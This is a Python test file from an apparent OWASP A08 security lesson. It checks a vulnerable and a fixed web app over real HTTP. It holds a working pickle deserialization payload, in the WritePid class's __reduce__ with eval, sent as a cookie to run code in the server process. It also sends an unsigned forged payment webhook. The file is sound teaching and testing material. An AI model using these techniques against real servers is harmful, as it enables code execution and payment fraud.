"""A08 over real HTTP: the pickle cookie runs code inside the uvicorn process; webhooks need a signature.

Author: Animesh Kumar Dubey

The payload writes the server's process id to a file, which proves the code ran in the server
(another process than the test), not in the test that built the cookie.
"""

import base64
import json
import os
import pickle
import time
import urllib.error
import urllib.request
from pathlib import Path

from testkit import serve_python

import owasp_a08_fixed.app as fixed_app

LESSON = Path(__file__).resolve().parents[2]
SECRET = "whsec-integration-only-not-a-secret"


class WritePid:
    def __init__(self, marker):
        self.marker = str(marker)

    def __reduce__(self):
        return eval, (f"__import__('pathlib').Path({self.marker!r}).write_text(str(__import__('os').getpid())) and {{}}",)


def request(method, url, body=None, headers=None):
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read())


def run_attacks(base, marker):
    cookie = base64.b64encode(pickle.dumps(WritePid(marker))).decode()
    prefs = request("GET", base + "/prefs", headers={"Cookie": f"prefs={cookie}"})[0]
    body = json.dumps({"id": "evt_http", "order_id": 1, "status": "paid"}).encode()
    unsigned = request("POST", base + "/webhooks/payment", body, {"Content-Type": "application/json"})[0]
    order = request("GET", base + "/orders/1")[1]["status"]
    return prefs, unsigned, order, body


def test_vulnerable_runs_attacker_code_in_the_server_process(tmp_path):
    marker = tmp_path / "pid"
    with serve_python("owasp_a08_vuln.app:app", cwd=LESSON / "vulnerable" / "python") as base:
        prefs, unsigned, order, _ = run_attacks(base, marker)
    assert prefs == 200 and int(marker.read_text()) != os.getpid()
    assert unsigned == 200 and order == "paid"


def test_fixed_refuses_both_and_accepts_a_signed_webhook(tmp_path):
    marker = tmp_path / "pid"
    with serve_python("owasp_a08_fixed.app:app", cwd=LESSON / "fixed" / "python",
                      env={"A08_WEBHOOK_SECRET": SECRET}) as base:
        prefs, unsigned, order, body = run_attacks(base, marker)
        sig = fixed_app.webhook_signature(SECRET.encode(), int(time.time()), body)
        signed = request("POST", base + "/webhooks/payment", body, {"Content-Type": "application/json", "X-Signature": sig})
        paid = request("GET", base + "/orders/1")[1]["status"]
    assert prefs == 400 and not marker.exists()
    assert unsigned == 401 and order == "unpaid"
    assert signed == (200, {"received": "evt_http", "duplicate": False}) and paid == "paid"
